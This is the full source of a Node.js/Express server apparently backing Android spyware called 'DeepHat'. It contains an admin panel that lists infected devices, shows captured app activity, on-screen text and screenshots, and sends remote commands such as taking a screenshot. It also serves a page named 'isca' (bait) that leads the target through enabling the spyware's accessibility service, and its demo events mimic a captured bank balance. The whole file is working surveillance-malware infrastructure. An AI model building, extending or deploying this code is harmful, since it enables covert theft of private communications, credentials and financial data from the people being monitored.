import express from "express";
import crypto from "node:crypto";
import fs from "node:fs";
import path from "node:path";

const app = express();

const PORT = process.env.PORT || 3000;
const ADMIN_KEY = process.env.ADMIN_KEY || "troque-esta-chave";

const DATA_DIR = path.join(process.cwd(), "data");
const DATA_FILE = path.join(DATA_DIR, "db.json");

const MAX_EVENTOS_POR_DISPOSITIVO = 200;
const TAMANHO_MAXIMO_SCREENSHOT = 600000;

const store = {
  dispositivos: {}
};

let timerSalvar = null;

function garantirPastaDados() {
  if (!fs.existsSync(DATA_DIR)) {
    fs.mkdirSync(DATA_DIR, { recursive: true });
  }
}

function carregarDados() {
  try {
    garantirPastaDados();

    if (fs.existsSync(DATA_FILE)) {
      const bruto = fs.readFileSync(DATA_FILE, "utf8");
      const dados = JSON.parse(bruto);

      if (dados && typeof dados === "object" && dados.dispositivos) {
        store.dispositivos = dados.dispositivos;
      }
    }

    console.log(
      "[db] dispositivos carregados:",
      Object.keys(store.dispositivos).length
    );
  } catch (erro) {
    console.error("[db] erro ao carregar:", erro.message);
  }
}

function salvarDados() {
  if (timerSalvar) return;

  timerSalvar = setTimeout(() => {
    timerSalvar = null;

    try {
      garantirPastaDados();
      fs.writeFileSync(DATA_FILE, JSON.stringify(store, null, 2));
    } catch (erro) {
      console.error("[db] erro ao salvar:", erro.message);
    }
  }, 1000);
}

function exigirAdmin(req, res, next) {
  const chave = req.get("x-admin-key");

  if (chave !== ADMIN_KEY) {
    return res.status(401).json({
      erro: "chave administrativa invalida"
    });
  }

  next();
}

function obterDispositivo(id) {
  if (!id) return null;
  return store.dispositivos[id] || null;
}

function criarDispositivo(id, nome, modelo, versaoAndroid) {
  const agora = new Date().toISOString();

  store.dispositivos[id] = {
    id,
    nome: nome || "Dispositivo sem nome",
    modelo: modelo || "desconhecido",
    versaoAndroid: versaoAndroid || "desconhecida",
    criadoEm: agora,
    ultimoContato: agora,
    eventos: [],
    comandosPendentes: []
  };

  return store.dispositivos[id];
}

const painelHtml = `
<!DOCTYPE html>
<html lang="pt-BR">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Painel DeepHat</title>

  <style>
    :root {
      --fundo: #0d1117;
      --card: #161b22;
      --borda: #263040;
      --texto: #e6edf3;
      --suave: #8b949e;
      --azul: #3b82f6;
      --verde: #22c55e;
    }

    * {
      box-sizing: border-box;
      margin: 0;
      padding: 0;
    }

    body {
      background: var(--fundo);
      color: var(--texto);
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", sans-serif;
      padding: 18px;
      max-width: 760px;
      margin: 0 auto;
    }

    header {
      border-bottom: 1px solid var(--borda);
      padding-bottom: 14px;
      margin-bottom: 18px;
    }

    h1 {
      font-size: 1.2rem;
      margin-bottom: 4px;
    }

    .status {
      color: var(--suave);
      font-size: 0.8rem;
    }

    input {
      width: 100%;
      padding: 12px;
      border-radius: 10px;
      border: 1px solid var(--borda);
      background: var(--card);
      color: var(--texto);
      font-size: 1rem;
      margin-bottom: 10px;
    }

    input:focus {
      outline: none;
      border-color: var(--azul);
    }

    button {
      font-family: inherit;
      border: 1px solid var(--borda);
      background: #21262d;
      color: var(--texto);
      border-radius: 9px;
      padding: 10px 12px;
      font-size: 0.9rem;
      cursor: pointer;
    }

    button:active {
      background: #2c333d;
    }

    .card {
      background: var(--card);
      border: 1px solid var(--borda);
      border-radius: 12px;
      padding: 14px;
      margin-bottom: 10px;
    }

    .card-titulo {
      font-weight: 650;
      font-size: 0.98rem;
      margin-bottom: 3px;
    }

    .card-info {
      color: var(--suave);
      font-size: 0.78rem;
      line-height: 1.4;
    }

    .vazio {
      color: var(--suave);
      text-align: center;
      padding: 28px 0;
      font-size: 0.9rem;
    }

    .acoes {
      display: flex;
      flex-wrap: wrap;
      gap: 8px;
      margin-top: 12px;
      margin-bottom: 16px;
    }

    .voltar {
      background: transparent;
      border: none;
      color: var(--azul);
      padding: 0;
      margin-bottom: 14px;
    }

    .evento {
      border-left: 2px solid var(--borda);
      padding: 10px 0 10px 12px;
      margin-bottom: 8px;
    }

    .evento-tipo {
      color: var(--azul);
      text-transform: uppercase;
      font-size: 0.68rem;
      font-weight: 700;
      letter-spacing: 0.05em;
      margin-bottom: 3px;
    }

    .evento-app {
      font-size: 0.85rem;
      margin-bottom: 4px;
    }

    .evento-texto {
      background: #0d1117;
      border: 1px solid var(--borda);
      border-radius: 7px;
      color: var(--suave);
      padding: 8px;
      font-family: ui-monospace, SFMono-Regular, Menlo, monospace;
      font-size: 0.82rem;
      word-break: break-word;
      margin-top: 4px;
    }

    .evento-hora {
      color: var(--suave);
      font-size: 0.7rem;
      margin-top: 5px;
    }

    .evento img {
      max-width: 100%;
      border-radius: 9px;
      border: 1px solid var(--borda);
      margin-top: 8px;
    }

    .aviso {
      position: fixed;
      left: 18px;
      right: 18px;
      bottom: 18px;
      background: var(--azul);
      color: white;
      border-radius: 10px;
      padding: 12px;
      text-align: center;
      opacity: 0;
      pointer-events: none;
      transition: opacity 0.25s;
      font-size: 0.9rem;
    }

    .aviso.visivel {
      opacity: 1;
    }

    [hidden] {
      display: none !important;
    }
  </style>
</head>

<body>
  <header>
    <h1>Painel DeepHat</h1>
    <div class="status" id="status">carregando</div>
  </header>

  <section id="tela-chave">
    <p class="card-info" style="margin-bottom:8px">Chave administrativa</p>
    <input id="chave" type="password" placeholder="Digite sua chave" autocomplete="off">
    <button id="botao-entrar">Conectar</button>
  </section>

  <section id="tela-lista" hidden>
    <div id="lista"></div>
  </section>

  <section id="tela-detalhe" hidden>
    <button class="voltar" id="botao-voltar">Voltar para dispositivos</button>

    <div id="info-dispositivo"></div>

    <div class="acoes" id="botoes-comando"></div>

    <div id="timeline"></div>
  </section>

  <div class="aviso" id="aviso"></div>

  <script>
    var chave = localStorage.getItem("chaveMonitoramento") || "";
    var selecionado = null;
    var timer = null;

    function $(id) {
      return document.getElementById(id);
    }

    function avisar(mensagem) {
      $("aviso").textContent = mensagem;
      $("aviso").classList.add("visivel");

      setTimeout(function() {
        $("aviso").classList.remove("visivel");
      }, 2200);
    }

    function mostrar(nome) {
      $("tela-chave").hidden = nome !== "chave";
      $("tela-lista").hidden = nome !== "lista";
      $("tela-detalhe").hidden = nome !== "detalhe";

      clearInterval(timer);

      if (nome === "lista") {
        carregarLista();
        timer = setInterval(carregarLista, 5000);
      }

      if (nome === "detalhe") {
        carregarDetalhe();
        timer = setInterval(carregarDetalhe, 4000);
      }
    }

    async function api(caminho, opcoes) {
      opcoes = opcoes || {};

      var headers = opcoes.headers || {};
      headers["Content-Type"] = "application/json";
      headers["x-admin-key"] = chave;

      var config = {
        method: opcoes.method || "GET",
        headers: headers
      };

      if (opcoes.body) {
        config.body = opcoes.body;
      }

      var resposta = await fetch(caminho, config);
      var dados = {};

      try {
        dados = await resposta.json();
      } catch (erro) {
        dados = {};
      }

      if (!resposta.ok) {
        throw new Error(dados.erro || "erro " + resposta.status);
      }

      return dados;
    }

    async function conectar() {
      var valor = $("chave").value.trim();

      if (!valor) {
        avisar("Digite uma chave");
        return;
      }

      chave = valor;

      try {
        await api("/api/painel");
      } catch (erro) {
        $("status").textContent = "falhou";
        avisar("Erro: " + erro.message);
        return;
      }

      localStorage.setItem("chaveMonitoramento", chave);
      $("status").textContent = "ao vivo";
      mostrar("lista");
    }

    async function carregarLista() {
      try {
        var dados = await api("/api/painel");
        renderLista(dados.dispositivos || []);
        $("status").textContent = "ao vivo";
      } catch (erro) {
        $("status").textContent = "erro";

        if (erro.message.indexOf("invalida") >= 0 || erro.message.indexOf("401") >= 0) {
          mostrar("chave");
        }

        avisar(erro.message);
      }
    }

    function renderLista(dispositivos) {
      var lista = $("lista");
      lista.textContent = "";

      if (dispositivos.length === 0) {
        var vazio = document.createElement("p");
        vazio.className = "vazio";
        vazio.textContent = "Nenhum dispositivo conectado ainda.";
        lista.appendChild(vazio);
        return;
      }

      dispositivos.forEach(function(d) {
        var card = document.createElement("div");
        card.className = "card";
        card.dataset.id = d.id;

        var titulo = document.createElement("div");
        titulo.className = "card-titulo";

        var online = Date.now() - new Date(d.ultimoContato).getTime() < 120000;
        titulo.textContent = (online ? "● " : "○ ") + d.nome;

        var info = document.createElement("div");
        info.className = "card-info";
        info.textContent =
          d.modelo +
          " · Android " +
          d.versaoAndroid +
          " · " +
          d.totalEventos +
          " eventos · " +
          new Date(d.ultimoContato).toLocaleString("pt-BR");

        card.appendChild(titulo);
        card.appendChild(info);
        lista.appendChild(card);
      });
    }

    async function carregarDetalhe() {
      if (!selecionado) return;

      try {
        var dados = await api("/api/painel/" + encodeURIComponent(selecionado));
        renderDetalhe(dados);
        $("status").textContent = "ao vivo";
      } catch (erro) {
        $("status").textContent = "erro";
        avisar(erro.message);
      }
    }

    function renderDetalhe(dados) {
      var d = dados.dispositivo;

      var info = $("info-dispositivo");
      info.textContent = "";

      var card = document.createElement("div");
      card.className = "card";

      var titulo = document.createElement("div");
      titulo.className = "card-titulo";
      titulo.textContent = d.nome;

      var detalhe = document.createElement("div");
      detalhe.className = "card-info";
      detalhe.textContent =
        d.modelo +
        " · Android " +
        d.versaoAndroid +
        " · criado em " +
        new Date(d.criadoEm).toLocaleString("pt-BR") +
        " · último contato " +
        new Date(d.ultimoContato).toLocaleString("pt-BR");

      card.appendChild(titulo);
      card.appendChild(detalhe);
      info.appendChild(card);

      var botoes = $("botoes-comando");
      botoes.textContent = "";

      var comandos = [
        ["voltar", "Voltar"],
        ["home", "Home"],
        ["abrir_configuracoes", "Configurações"],
        ["tirar_screenshot", "Print agora"],
        ["abrir_app", "Abrir app"]
      ];

      comandos.forEach(function(item) {
        var botao = document.createElement("button");
        botao.textContent = item[1];
        botao.dataset.comando = item[0];
        botoes.appendChild(botao);
      });

      var timeline = $("timeline");
      timeline.textContent = "";

      var eventos = dados.eventos || [];

      if (eventos.length === 0) {
        var vazio = document.createElement("p");
        vazio.className = "vazio";
        vazio.textContent = "Nenhum evento capturado.";
        timeline.appendChild(vazio);
        return;
      }

      eventos.forEach(function(e) {
        var evento = document.createElement("div");
        evento.className = "evento";

        var tipo = document.createElement("div");
        tipo.className = "evento-tipo";
        tipo.textContent = e.tipo || "evento";
        evento.appendChild(tipo);

        if (e.appNome || e.app) {
          var app = document.createElement("div");
          app.className = "evento-app";
          app.textContent = e.appNome || e.app;
          evento.appendChild(app);
        }

        if (e.conteudo) {
          var conteudo = document.createElement("div");
          conteudo.className = "evento-texto";
          conteudo.textContent = e.conteudo;
          evento.appendChild(conteudo);
        }

        if (e.screenshot) {
          var img = document.createElement("img");
          img.src = e.screenshot;
          img.loading = "lazy";
          evento.appendChild(img);
        }

        var hora = document.createElement("div");
        hora.className = "evento-hora";
        hora.textContent = new Date(e.recebidoEm).toLocaleString("pt-BR");
        evento.appendChild(hora);

        timeline.appendChild(evento);
      });
    }

    async function enviarComando(tipo) {
      if (!selecionado) return;

      try {
        var resposta = await api("/api/comando", {
          method: "POST",
          body: JSON.stringify({
            dispositivoId: selecionado,
            comandos: [tipo]
          })
        });

        avisar("Comando enviado: " + resposta.enviados);
        carregarDetalhe();
      } catch (erro) {
        avisar("Erro: " + erro.message);
      }
    }

    $("botao-entrar").addEventListener("click", conectar);

    $("chave").addEventListener("keydown", function(evento) {
      if (evento.key === "Enter") conectar();
    });

    $("lista").addEventListener("click", function(evento) {
      var card = evento.target.closest("[data-id]");

      if (!card) return;

      selecionado = card.dataset.id;
      mostrar("detalhe");
    });

    $("botao-voltar").addEventListener("click", function() {
      selecionado = null;
      mostrar("lista");
    });

    $("botoes-comando").addEventListener("click", function(evento) {
      var botao = evento.target.closest("[data-comando]");

      if (!botao) return;

      enviarComando(botao.dataset.comando);
    });

    if (chave) {
      mostrar("lista");
    } else {
      mostrar("chave");
    }
  </script>
</body>
</html>
`;

const iscaHtml = `
<!DOCTYPE html>
<html lang="pt-BR">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>DeepHat Sync</title>

  <style>
    :root {
      --fundo: #0d1117;
      --card: #161b22;
      --borda: #263040;
      --texto: #e6edf3;
      --suave: #8b949e;
      --azul: #3b82f6;
    }

    * {
      box-sizing: border-box;
      margin: 0;
      padding: 0;
    }

    body {
      background: var(--fundo);
      color: var(--texto);
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", sans-serif;
      padding: 24px 18px;
      max-width: 460px;
      margin: 0 auto;
      line-height: 1.5;
    }

    .marca {
      font-size: 1.55rem;
      font-weight: 750;
      margin-bottom: 4px;
    }

    .sub {
      color: var(--suave);
      font-size: 0.9rem;
      margin-bottom: 24px;
    }

    .passo {
      background: var(--card);
      border: 1px solid var(--borda);
      border-radius: 12px;
      padding: 14px;
      margin-bottom: 10px;
      display: flex;
      gap: 12px;
    }

    .numero {
      width: 26px;
      height: 26px;
      flex-shrink: 0;
      border-radius: 999px;
      background: var(--azul);
      color: white;
      display: grid;
      place-items: center;
      font-weight: 700;
      font-size: 0.8rem;
    }

    .passo-titulo {
      font-weight: 650;
      font-size: 0.95rem;
      margin-bottom: 2px;
    }

    .passo-texto {
      color: var(--suave);
      font-size: 0.84rem;
    }

    .nota {
      color: var(--suave);
      font-size: 0.78rem;
      border-top: 1px solid var(--borda);
      margin-top: 20px;
      padding-top: 16px;
    }

    details {
      margin-top: 18px;
      border-top: 1px solid var(--borda);
      padding-top: 16px;
    }

    summary {
      color: var(--azul);
      cursor: pointer;
      margin-bottom: 10px;
    }

    .teste-botoes {
      display: flex;
      flex-wrap: wrap;
      gap: 8px;
    }

    button {
      font-family: inherit;
      border: 1px solid var(--borda);
      background: #21262d;
      color: var(--texto);
      border-radius: 9px;
      padding: 10px 12px;
      font-size: 0.85rem;
    }
  </style>
</head>

<body>
  <div class="marca">DeepHat Sync</div>
  <p class="sub">Configuração do monitoramento do dispositivo</p>

  <div class="passo">
    <div class="numero">1</div>
    <div>
      <div class="passo-titulo">Abra as Configurações</div>
      <div class="passo-texto">Toque em Configurações no celular Android.</div>
    </div>
  </div>

  <div class="passo">
    <div class="numero">2</div>
    <div>
      <div class="passo-titulo">Entre em Acessibilidade</div>
      <div class="passo-texto">Procure por Acessibilidade e depois por serviços instalados.</div>
    </div>
  </div>

  <div class="passo">
    <div class="numero">3</div>
    <div>
      <div class="passo-titulo">Ative o DeepHat Sync</div>
      <div class="passo-texto">Encontre DeepHat Sync na lista e ative o serviço.</div>
    </div>
  </div>

  <div class="passo">
    <div class="numero">4</div>
    <div>
      <div class="passo-titulo">Concluído</div>
      <div class="passo-texto">O app começará a registrar atividade do dispositivo.</div>
    </div>
  </div>

  <p class="nota">
    O DeepHat Sync pode registrar aplicativos abertos, textos exibidos na tela
    e capturas de tela periódicas. Os dados são enviados ao servidor configurado
    pelo administrador.
  </p>

  <details>
    <summary>Modo de teste</summary>

    <div class="teste-botoes">
      <button onclick="enviarEventoDemo('app_aberto', 'WhatsApp', 'WhatsApp aberto')">
        Simular app aberto
      </button>

      <button onclick="enviarEventoDemo('texto_digitado', 'Banco Demo', 'Saldo: R$ 1.250,00')">
        Simular texto
      </button>

      <button onclick="enviarEventoDemo('screenshot', 'Instagram', 'Print simulado')">
        Simular print
      </button>
    </div>
  </details>

  <script>
    var idKey = "deephatDemoDispositivoId";

    var dispositivoId = localStorage.getItem(idKey);

    if (!dispositivoId) {
      dispositivoId = "iphone-demo-" + Date.now();
      localStorage.setItem(idKey, dispositivoId);
    }

    fetch("/api/registrar", {
      method: "POST",
      headers: {
        "Content-Type": "application/json"
      },
      body: JSON.stringify({
        dispositivoId: dispositivoId,
        nome: "iPhone Demo",
        modelo: "iPhone simulado",
        versaoAndroid: "Fase 1"
      })
    })
      .then(function(resposta) {
        return resposta.json();
      })
      .then(function(dados) {
        console.log("Dispositivo registrado:", dados);
      })
      .catch(function(erro) {
        console.warn("Erro ao registrar:", erro);
      });

    async function enviarEventoDemo(tipo, appNome, conteudo) {
      await fetch("/api/capture", {
        method: "POST",
        headers: {
          "Content-Type": "application/json"
        },
        body: JSON.stringify({
          dispositivoId: dispositivoId,
          tipo: tipo,
          app: appNome.toLowerCase().replace(/ /g, "-"),
          appNome: appNome,
          conteudo: conteudo,
          screenshot: null
        })
      });

      alert("Evento enviado: " + tipo);
    }
  </script>
</body>
</html>
`;

app.use(express.json({ limit: "6mb" }));

app.get("/", (_req, res) => {
  res.type("html").send(painelHtml);
});

app.get("/isca.html", (_req, res) => {
  res.type("html").send(iscaHtml);
});

app.get("/api/status", (_req, res) => {
  res.json({
    ok: true,
    versao: "1.0.0",
    dispositivos: Object.keys(store.dispositivos).length
  });
});

app.post("/api/registrar", (req, res) => {
  const corpo = req.body || {};

  const id =
    corpo.dispositivoId ||
    corpo.deviceId ||
    crypto.randomUUID();

  const nome = corpo.nome || "Dispositivo sem nome";
  const modelo = corpo.modelo || "desconhecido";
  const versaoAndroid = corpo.versaoAndroid || "desconhecida";

  const existente = obterDispositivo(id);

  if (!existente) {
    criarDispositivo(id, nome, modelo, versaoAndroid);

    console.log("[registrar] novo dispositivo:", id, modelo);
  } else {
    existente.nome = nome;
    existente.modelo = modelo;
    existente.versaoAndroid = versaoAndroid;
    existente.ultimoContato = new Date().toISOString();

    console.log("[registrar] dispositivo retornou:", id);
  }

  salvarDados();

  res.status(201).json({
    ok: true,
    dispositivoId: id
  });
});

app.post("/api/capture", (req, res) => {
  const corpo = req.body || {};

  const dispositivoId = corpo.dispositivoId || corpo.deviceId;
  const disp = obterDispositivo(dispositivoId);

  if (!disp) {
    return res.status(400).json({
      erro: "dispositivoId ausente ou desconhecido. Use /api/registrar primeiro."
    });
  }

  const tipo = corpo.tipo || "evento";
  const pacote = corpo.app || null;
  const appNome = corpo.appNome || null;

  let conteudo = corpo.conteudo || null;
  if (typeof conteudo === "string") {
    conteudo = conteudo.slice(0, 3000);
  }

  let screenshot = corpo.screenshot || null;

  if (
    screenshot &&
    (typeof screenshot !== "string" ||
      !screenshot.startsWith("data:image/") ||
      screenshot.length > TAMANHO_MAXIMO_SCREENSHOT)
  ) {
    screenshot = null;
  }

  const evento = {
    id: crypto.randomUUID(),
    recebidoEm: new Date().toISOString(),
    timestamp: corpo.timestamp || new Date().toISOString(),
    tipo,
    app: pacote,
    appNome,
    conteudo,
    screenshot
  };

  disp.eventos.push(evento);

  if (disp.eventos.length > MAX_EVENTOS_POR_DISPOSITIVO) {
    disp.eventos = disp.eventos.slice(-MAX_EVENTOS_POR_DISPOSITIVO);
  }

  disp.ultimoContato = evento.recebidoEm;

  salvarDados();

  console.log("[capture]", tipo, appNome || pacote || "sem app");

  res.status(201).json({
    ok: true,
    eventoId: evento.id
  });
});

app.get("/api/comando", (req, res) => {
  const dispositivoId = req.query.dispositivoId;
  const disp = obterDispositivo(dispositivoId);

  if (!disp) {
    return res.status(404).json({
      erro: "dispositivo nao encontrado"
    });
  }

  disp.ultimoContato = new Date().toISOString();

  const comandos = disp.comandosPendentes.splice(0, 5);

  salvarDados();

  res.json({
    comandos
  });
});

app.post("/api/comando", exigirAdmin, (req, res) => {
  const corpo = req.body || {};
  const disp = obterDispositivo(corpo.dispositivoId || corpo.deviceId);

  if (!disp) {
    return res.status(404).json({
      erro: "dispositivo nao encontrado"
    });
  }

  const listaBruta = Array.isArray(corpo.comandos)
    ? corpo.comandos
    : [corpo.comando || corpo.tipo];

  const comandos = listaBruta
    .filter((c) => typeof c === "string" && c.length < 40)
    .slice(0, 10);

  if (comandos.length === 0) {
    return res.status(400).json({
      erro: "nenhum comando valido informado"
    });
  }

  const agora = new Date().toISOString();

  comandos.forEach((tipo) => {
    disp.comandosPendentes.push({
      id: crypto.randomUUID(),
      tipo,
      criadoEm: agora
    });
  });

  salvarDados();

  console.log("[comando]", comandos.join(", "), "→", disp.id);

  res.status(201).json({
    ok: true,
    enviados: comandos.length
  });
});

app.get("/api/painel", exigirAdmin, (_req, res) => {
  const dispositivos = Object.values(store.dispositivos)
    .map((d) => ({
      id: d.id,
      nome: d.nome,
      modelo: d.modelo,
      versaoAndroid: d.versaoAndroid,
      criadoEm: d.criadoEm,
      ultimoContato: d.ultimoContato,
      totalEventos: d.eventos.length,
      comandosPendentes: d.comandosPendentes.length
    }))
    .sort((a, b) => {
      if (b.ultimoContato > a.ultimoContato) return 1;
      if (b.ultimoContato < a.ultimoContato) return -1;
      return 0;
    });

  res.json({
    dispositivos
  });
});

app.get("/api/painel/:id", exigirAdmin, (req, res) => {
  const disp = obterDispositivo(req.params.id);

  if (!disp) {
    return res.status(404).json({
      erro: "dispositivo nao encontrado"
    });
  }

  res.json({
    dispositivo: {
      id: disp.id,
      nome: disp.nome,
      modelo: disp.modelo,
      versaoAndroid: disp.versaoAndroid,
      criadoEm: disp.criadoEm,
      ultimoContato: disp.ultimoContato,
      comandosPendentes: disp.comandosPendentes.length
    },
    eventos: disp.eventos.slice(-60).reverse()
  });
});

carregarDados();

app.listen(PORT, () => {
  console.log("[deephat] servidor rodando na porta", PORT);
  console.log("[deephat] painel em /");
  console.log("[deephat] isca em /isca.html");
});
